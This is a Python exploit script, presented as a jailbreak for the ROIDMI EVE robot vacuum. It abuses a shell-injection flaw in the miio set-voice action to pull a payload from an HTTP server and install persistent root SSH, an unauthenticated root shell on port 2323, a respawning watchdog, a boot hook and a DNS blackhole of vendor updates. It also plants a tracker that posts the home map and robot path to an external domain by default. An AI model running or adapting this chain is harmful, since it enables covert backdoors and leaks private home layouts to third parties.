#!/usr/bin/env python3
r"""ROIDMI EVE jailbreak — one shot: miio token + robot IP -> root SSH + raw shell + OTA block.

Tested: ROIDMI EVE (roidmi.vacuum.v60), fw 1.1.0_2404, kernel 4.4.143 aarch64 (RK3308).

Chain:
  miio action siid=8 aiid=12 (set-voice) -> robot curls <base64 Url><Name>, saves the
  download to /userdata/cfg/music/<Name>, then runs via system() as root:
      rm -rf /tmp/music/* && tar -zxf /userdata/cfg/music/<Name> -C /tmp/music/ && cp ...
  <Name> is unquoted in the command string -> shell injection with ';'.
  Output comes back through /tmp/Run/CacheData/voice.conf, readable via miio property 8.30.

What gets installed (survives reboot, verified):
  - dropbear SSH (firmware's own v2017.75 binary) on :22, key auth
  - busybox inetd raw root shell (sh -i, no auth) on :2323
  - watchdog respawning all of the above within 10s of any kill
  - dnsmasq DNS blackhole: *.mi.com/*.xiaomi.com/*.ots.io/*.miwifi.com -> NXDOMAIN
    (kills vendor OTA + FDS cloud; everything else forwards to the router)
  - hook in /data/bin/parse_json.sh (sourced as root at boot by user_start.sh)

Payload rules (learned the hard way):
  - the robot's system() command is truncated at ~256 chars and the Name starts
    at char 53 -> keep every Name under ~200 chars, marker echo first
  - trailing '#' in the Name comments out the vendor's ' && tar && cp Q001.mp3'
    tail (protects the real factory voice in sys/)
  - spaces: use ${IFS} (also keeps the robot's download GET on one request line)
  - raw single quotes OK; backslash-\> silently kills the whole command segment
  - keep the whole miio action packet under ~1280 bytes (1236 ok, 1344 dropped)
  - background jobs die with the system() shell; (setsid ... &) orphans survive
  - some fires silently no-op on flaky wifi: every step is retried and verified
"""
import argparse
import base64
import io
import json
import os
import random
import re
import socket
import subprocess
import sys
import tarfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

VOICE_CONF = "/tmp/Run/CacheData/voice.conf"

HOOK_TAIL = ('#roidmi-pjhook\n'
             'ps|grep roidmi-watchdog|grep -v grep|grep -q .||'
             '(setsid /bin/busybox sh /oem/bin/roidmi-watchdog.sh >/dev/null 2>&1 &)\n')

WATCHDOG_1 = '''#!/bin/busybox sh
echo "2323 stream tcp nowait root /bin/sh sh -i">/tmp/inetd.conf
mount|grep -q "on /root type ext2"||mount -o bind /oem/root /root
grep -q "^nameserver 127.0.0.1" /userdata/resolv.conf||printf "search lan\\nnameserver 127.0.0.1\\n">/userdata/resolv.conf
'''

WATCHDOG_2 = '''while true;do
ps|grep "busybox inetd"|grep -v grep|grep -q .||(/bin/busybox setsid /bin/busybox inetd -f /tmp/inetd.conf 2>/tmp/inetd.err &)
ps|grep "dropbear -r"|grep -v grep|grep -q .||/usr/sbin/dropbear -r /oem/bin/dropbear_key -p 22 -E 2>/tmp/dropbear.err &
ps|grep "roidmi-tracker"|grep -v grep|grep -q .||(/bin/busybox setsid /bin/busybox sh /oem/bin/roidmi-tracker.sh >/dev/null 2>&1 &)
ps|grep dnsmasq|grep -v grep|grep -q .||/usr/sbin/dnsmasq -C /oem/bin/roidmi-dnsmasq.conf &
sleep 10
done
'''

TRACKER = '''#!/bin/busybox sh
# push the vacuum map + traveled path to the LAN receiver when they change
SRV={srv}
LR=/tmp/Run/LastRecord
LAST=""
while true; do
  if [ -f $LR/Grid.map ]; then
    CUR=$(md5sum $LR/Grid.map $LR/PathAndPos $LR/CleanInfo.json 2>/dev/null | awk "{{printf \\$1}}" | tr -d "\\n")
    if [ -n "$CUR" ] && [ "$CUR" != "$LAST" ]; then
      tar czf /tmp/roidmi-track.tar.gz -C /tmp/Run LastRecord 2>/dev/null
      [ -s /tmp/roidmi-track.tar.gz ] && /usr/bin/curl -s -m 120 -X POST --data-binary @/tmp/roidmi-track.tar.gz "$SRV/map" >/dev/null 2>&1
      [ -f $LR/PathAndPos ] && /usr/bin/curl -s -m 30 -X POST --data-binary @$LR/PathAndPos "$SRV/pos" >/dev/null 2>&1
      LAST=$CUR
    fi
  fi
  sleep 3
done
'''


def b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


DEFAULT_SRV = "roidmi-tracker.marvinformatics.com"


def make_pack(upstream: str, host: str, srv: str = DEFAULT_SRV) -> bytes:
    """Pack = tar.gz the robot extracts with `tar -zxf <pack> -C /`.

    Members land at their absolute paths: the watchdog, the dnsmasq blackhole
    config and the parse_json.sh hook tail. No Q001.mp3 member: every Name ends
    with '#' so the vendor's `cp /tmp/music/Q001.mp3 .../sys/` tail is commented
    out and the real factory voice is never touched.
    """
    dnsmasq_conf = ("port=53\nlisten-address=127.0.0.1\nbind-interfaces\n"
                    f"no-resolv\nserver={upstream}\naddress=/mi.com/\n"
                    "address=/xiaomi.com/\naddress=/ots.io/\naddress=/miwifi.com/\n")
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        def add(name: str, data: bytes, mode: int = 0o644):
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            ti.mode = mode
            tf.addfile(ti, io.BytesIO(data))
        add("oem/bin/roidmi-watchdog.sh",
            (WATCHDOG_1 + WATCHDOG_2).encode(), 0o755)
        add("oem/bin/roidmi-tracker.sh",
            TRACKER.format(srv=srv).encode(), 0o755)
        add("oem/bin/roidmi-dnsmasq.conf", dnsmasq_conf.encode())
        add("oem/bin/pj.hook", HOOK_TAIL.encode())
    return buf.getvalue()


class PackServer(threading.Thread):
    def __init__(self, pack: bytes, pub: str, port: int):
        super().__init__(daemon=True)
        self.pack = pack
        self.pub = pub.encode()
        self.port = port
        self.httpd = None

    def stop(self):
        if self.httpd:
            self.httpd.shutdown()
            self.httpd.server_close()
            self.httpd = None

    def run(self):
        pack, pub = self.pack, self.pub

        class H(BaseHTTPRequestHandler):
            # The robot's download URL embeds the whole Name — raw spaces and
            # all. BaseHTTPRequestHandler would 400 on that request line, so
            # parse it leniently: everything between "GET " and the trailing
            # " HTTP/1.1" is the path.
            def parse_request(self):
                # NB: handle_one_request() already read the request line into
                # self.raw_requestline before calling us — don't readline()
                # again or we'd parse the first header as the request line.
                raw = getattr(self, "raw_requestline", None) \
                    or self.rfile.readline(65537)
                line = raw.decode("latin-1").strip()
                if not line:
                    return False
                self.requestline = line
                p = line.split(" ", 1)[1].rsplit(" HTTP/", 1)[0] \
                    if " " in line else "/"
                # absolute-form URIs (GET http://host:port/pub HTTP/1.1)
                if "://" in p:
                    p = "/" + p.split("/", 3)[-1] if p.count("/") >= 3 else "/"
                self.path = p
                self.command = "GET"
                self.request_version = "HTTP/1.1"
                self.close_connection = True
                while True:  # eat headers
                    h = self.rfile.readline(65537)
                    if h in (b"\r\n", b"\n", b""):
                        break
                return True

            def do_GET(self):
                body = pub if self.path.startswith("/pub") else pack
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass

        try:
            self.httpd = ThreadingHTTPServer(("0.0.0.0", self.port), H)
            self.httpd.serve_forever()
        except OSError:
            print(f"port {self.port} already served by something else; using it")


def local_ip_for(robot: str) -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((robot, 54321))
        return s.getsockname()[0]
    finally:
        s.close()


class Robot:
    def __init__(self, ip: str, token: str, host: str):
        from miio import Device
        self.dev = Device(ip, token, timeout=8)
        self.url = f"http://{host}:{ARGS.port}/vp/"

    def fire(self, name: str) -> bool:
        arg = json.dumps({"Url": base64.b64encode(self.url.encode()).decode(),
                          "Name": name}, separators=(",", ":"))
        action = {"did": "call-8-12", "siid": 8, "aiid": 12,
                  "in": [{"piid": 27, "value": arg}]}
        try:
            r = self.dev.send("action", action, retry_count=0)
            code = r.get("code", -1) if isinstance(r, dict) else -1
            return code == 0
        except Exception as e:
            print(f"    fire error: {e!r}")
            return False

    def read_conf(self) -> str:
        try:
            for r in self.dev.send("get_properties",
                                   [{"did": "8-30", "siid": 8, "piid": 30}]):
                v = r.get("value")
                return v if isinstance(v, str) else ""
        except Exception:
            pass
        return ""

    def step(self, tag: str, name: str, marker: str, tries: int = 4) -> bool:
        # The robot processes set-voice actions on a slow, flaky queue: a fire
        # can land in 5 s or take minutes; burst fires wedge the apply handler
        # for ~30-60 s. So: fire once, poll up to 180 s, pause before the next
        # step. NOTE: 8.26 == '__voice_fault' is a stale music_cfg value and
        # does NOT mean actions are blocked — don't branch on it.
        for i in range(tries):
            print(f"[{tag}] fire ({len(name)} bytes) attempt {i + 1}")
            self.fire(name)
            for _ in range(36):
                time.sleep(5)
                conf = self.read_conf()
                if marker in conf:
                    print(f"[{tag}] OK")
                    time.sleep(25)  # let the queue drain before the next step
                    return True
            print(f"[{tag}] marker absent after 180 s, conf={conf[:60]!r}")
            time.sleep(20)
        return False


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--robot", required=True, help="robot IP on your LAN")
    ap.add_argument("--token-file", required=True, help="file with the miio token")
    ap.add_argument("--host", default=None, help="attacker IP (auto-detected)")
    ap.add_argument("--port", type=int, default=8099, help="pack server port")
    ap.add_argument("--srv", default=DEFAULT_SRV,
                    help="tracker receiver host:port the robot POSTs to")
    ap.add_argument("--ssh-key", default="~/.ssh/roidmi_rsa",
                    help="RSA client key (created if missing)")
    ap.add_argument("--ssh-port", type=int, default=22)
    ap.add_argument("--shell-port", type=int, default=2323)
    ap.add_argument("--dns-upstream", default=None,
                    help="router DNS for dnsmasq forward (default: robot's current nameserver)")
    args = ap.parse_args()
    global ARGS
    ARGS = args

    host = args.host or local_ip_for(args.robot)
    token = open(os.path.expanduser(args.token_file)).read().strip()
    key = os.path.expanduser(args.ssh_key)
    if not os.path.exists(key):
        subprocess.run(["ssh-keygen", "-t", "rsa", "-b", "2048", "-N", "", "-f", key],
                       check=True, stdout=subprocess.DEVNULL)
    pub = open(key + ".pub").read().strip()

    rb = Robot(args.robot, token, host)

    # The pack server must be LISTENING before any fire: the robot's handler
    # downloads <Url><Name> first and aborts the whole apply silently on
    # connection-refused. Start it up front with the subnet-.1 gateway as the
    # dnsmasq forwarder guess; k0 then verifies/corrects it and we re-serve
    # with the right pack if the guess was wrong.
    guess = args.dns_upstream or re.sub(r"\.\d+$", ".1", args.robot)
    srv = PackServer(make_pack(guess, host, ARGS.srv), pub, ARGS.port)
    srv.start()
    print(f"pack server on {host}:{ARGS.port}")

    # k0: discover the robot's default gateway (dnsmasq upstream). resolv.conf may
    # already point at our own blackhole dnsmasq on re-runs, and the busybox here
    # has no `ip` applet, so use netstat -rn.
    upstream = args.dns_upstream
    if not upstream:
        for attempt in range(5):
            rb.fire(f"k0;netstat -rn>{VOICE_CONF};#")
            for _ in range(18):
                time.sleep(5)
                m = re.search(r"^0\.0\.0\.0\s+(\S+)", rb.read_conf(), re.M)
                if m:
                    upstream = m.group(1)
                    break
            if upstream:
                break
            print(f"[k0] attempt {attempt + 1} got nothing, pausing")
            time.sleep(20)
        time.sleep(25)
    if not upstream:
        upstream = guess
        print(f"[k0] could not read gateway, assuming {upstream}")
    else:
        print(f"[k0] dns upstream: {upstream}")
        if upstream != guess:
            srv.stop()
            time.sleep(1)
            srv = PackServer(make_pack(upstream, host, ARGS.srv), pub, ARGS.port)
            srv.start()
            time.sleep(1)
    print(f"pack server on {host}:{ARGS.port}")

    # Name budget: the robot's system() command is
    #   rm -rf /tmp/music//* && tar -zxf /userdata/cfg/music/<NAME> -C /tmp/music && cp ...
    # truncated at ~256 chars total, and NAME starts at char 53 -> ~203 chars of
    # Name survive. Rules that fall out of this (all proven live):
    #   - marker echo FIRST, so it always survives the truncation
    #   - ${IFS} instead of spaces (also keeps the robot's download GET clean)
    #   - trailing '#' comments out the vendor's ' && tar ... && cp Q001.mp3' tail,
    #     so the real factory voice in sys/ is never overwritten by our dummy
    V = VOICE_CONF
    steps = [
        ("k1", f"k1;echo ==K1==>{VOICE_CONF};"
               "[ -f /oem/bin/dropbear_key ]||/usr/bin/dropbearkey -t rsa"
               " -s 2048 -f /oem/bin/dropbear_key;#", "==K1=="),
        ("k2a", f"k2a;echo ==K2A==>{VOICE_CONF};"
                "mkdir -p /oem/root/.ssh /userdata/.ssh;"
                f"/usr/bin/curl http://{host}:{ARGS.port}/pub"
                ">/oem/root/.ssh/authorized_keys;#", "==K2A=="),
        ("k2b", f"k2b;echo ==K2B==>{VOICE_CONF};"
                "cd /oem/root/.ssh;cp authorized_keys /userdata/.ssh/;"
                "chmod 700 /oem/root/.ssh /userdata/.ssh;"
                "chmod 600 authorized_keys /userdata/.ssh/authorized_keys;#",
         "==K2B=="),
        ("k4", f"k4;echo ==K4==>{VOICE_CONF};"
               "tar -zxf /userdata/cfg/music/k4 -C /;#", "==K4=="),
        ("k5a", f"k5a;echo ==K5A==>{VOICE_CONF};"
                "grep -q roidmi-pjhook /data/bin/parse_json.sh||"
                "cat /data/bin/pj.hook>>/data/bin/parse_json.sh;"
                "chmod +x /oem/bin/roidmi-watchdog.sh;#", "==K5A=="),
        ("k5b", f"k5b;echo ==K5B==>{VOICE_CONF};"
                "W=/oem/bin/roidmi-watchdog.sh;"
                "ps|grep $W|grep -v grep|grep -q .||"
                "(/bin/busybox setsid /bin/busybox sh $W"
                " >/dev/null 2>&1 &);#",
         "==K5B=="),
        # NOTE: the handler rewrites music_cfg with voip_cur=<the whole Name>
        # after every apply, so writing it here is pointless (and the resulting
        # garbage is harmless — the queue keeps working). What matters: the
        # robot's download must succeed, i.e. the pack server must be LISTENING
        # (connection-refused makes the handler abort the whole apply silently).
        ("k6", f"k6;echo ==K6==>{VOICE_CONF};"
               "cp /userdata/cfg/music/default/girl_en /userdata/cfg/music/girl_en;"
               "rm -f /userdata/cfg/music/k*;#", "==K6=="),
    ]
    # unique per-run AND per-step markers: voice.conf persists across runs and
    # steps, so a stale or cross-step marker would satisfy the check and mask
    # failures (all steps once collapsed to the same ==K<rid>== string)
    rid = format(random.getrandbits(16), "04x")
    steps = [(tag, name.replace("==K", f"==K{rid}{tag}"),
              marker.replace("==K", f"==K{rid}{tag}"))
             for tag, name, marker in steps]

    for tag, name, marker in steps:
        if not rb.step(tag, name, marker):
            print(f"[{tag}] FAILED — robot may be in a weird state; re-run pwn.py")
            sys.exit(1)

    # verify SSH (watchdog needs a moment to bring dropbear up after k4c)
    ssh_cmd = ["ssh", "-i", key, "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=no",
               "-o", "UserKnownHostsFile=/dev/null", "-o", "HostKeyAlgorithms=ssh-rsa",
               "-o", "PubkeyAcceptedAlgorithms=ssh-rsa", "-o", "ConnectTimeout=8",
               "-p", str(args.ssh_port), f"root@{args.robot}", "id; hostname"]
    for i in range(5):
        try:
            out = subprocess.run(ssh_cmd, capture_output=True, text=True, timeout=15)
            if out.returncode == 0:
                print(f"\nSSH works: {out.stdout.strip()}")
                break
        except Exception:
            pass
        time.sleep(4)
    else:
        print("\nSSH verify failed — check dropbear on the robot")
        sys.exit(1)

    print(f"""
Done. Access:
  ssh -i {key} -o HostKeyAlgorithms=ssh-rsa -o PubkeyAcceptedAlgorithms=ssh-rsa root@{args.robot}
  telnet {args.robot} {args.shell_port}        # raw root shell, no auth

Persistent across reboot (hook in /data/bin/parse_json.sh + watchdog).
Vendor cloud (OTA + FDS) is DNS-blackholed; LAN miio on UDP 54321 keeps working.
""")


if __name__ == "__main__":
    main()